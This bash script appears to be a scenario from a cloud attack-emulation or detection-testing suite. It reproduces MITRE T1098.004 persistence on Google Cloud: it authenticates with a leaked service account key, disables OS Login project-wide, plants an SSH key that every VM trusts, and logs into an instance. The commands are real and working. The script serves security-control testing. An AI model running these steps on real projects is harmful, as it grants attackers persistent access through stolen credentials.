#!/usr/bin/env bash
source "$(dirname "$0")/common.sh"

# Scenario 2a (default project) — T1098.004 Account Manipulation: SSH
# Authorized Keys. With the leaked key from scenario 1, the attacker turns
# OS Login off and plants a project-wide SSH key that every VM trusts.

# ssh-keygen runs locally (host-side key generation) in both modes.
require_cmd ssh-keygen

PROJECT_ID="${PROJECT_DEFAULT:-mitre-default}"
export MITRE_TECHNIQUE="T1098.004"
run_gcloud config set project "$PROJECT_ID"

expect_allowed "authenticate with leaked service account key" \
    run_gcloud auth activate-service-account --key-file key.json

# Use a local directory for SSH keys to avoid sandbox issues
mkdir -p .ssh_keys
SSH_KEY_PATH=".ssh_keys/persistence"
rm -f "$SSH_KEY_PATH" "${SSH_KEY_PATH}.pub"
ssh-keygen -t rsa -f "$SSH_KEY_PATH" -C "persistence-user" -q -N ""
chmod 400 "$SSH_KEY_PATH"
SSH_PUB_KEY=$(cat "${SSH_KEY_PATH}.pub")
printf 'persistence-user:%s\n' "$SSH_PUB_KEY" > persistence-ssh-metadata-config

expect_allowed "disable OS Login project-wide" \
    run_gcloud compute project-info add-metadata --metadata="enable-oslogin=FALSE"
expect_allowed "add project-wide SSH key" \
    run_gcloud compute project-info add-metadata --metadata-from-file ssh-keys=persistence-ssh-metadata-config

FIRST_IP=$(run_gcloud compute instances list \
    --format="value(networkInterfaces[0].accessConfigs[0].natIP)" | head -1)

export MITRE_TECHNIQUE="T1021"
expect_allowed "SSH to ${FIRST_IP} with the planted key" \
    run_cmd ssh -o BatchMode=yes -o ConnectTimeout=10 -i "$SSH_KEY_PATH" -l persistence-user "${FIRST_IP}" true

finish_controls
